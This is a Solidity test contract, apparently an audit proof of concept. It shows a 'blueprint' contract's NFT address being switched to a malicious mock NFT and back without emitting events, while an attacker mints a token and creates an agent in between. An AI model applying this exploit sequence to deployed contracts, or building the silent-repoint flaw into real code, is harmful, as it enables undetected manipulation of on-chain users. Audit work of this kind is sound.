// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 legitNFT = new MockERC721();
        MockERC721 maliciousNFT = new MockERC721();

        // Owner sets a legitimate NFT contract
        blueprint.setNFTContractAddress(address(legitNFT));

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Repoint to malicious NFT - no event emitted
        vm.recordLogs();
        blueprint.setNFTContractAddress(address(maliciousNFT));
        Vm.Log[] memory logs = vm.getRecordedLogs();
        assertEq(logs.length, 0, "event emitted on repoint");

        // Attacker mints NFT on malicious contract and creates agent
        maliciousNFT.mint(attacker, 1);
        vm.prank(attacker);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "proposal", address(0), "url", 1);

        // Repoint back to legit NFT - no event emitted
        vm.recordLogs();
        blueprint.setNFTContractAddress(address(legitNFT));
        logs = vm.getRecordedLogs();
        assertEq(logs.length, 0, "event emitted on restore");
    }
}
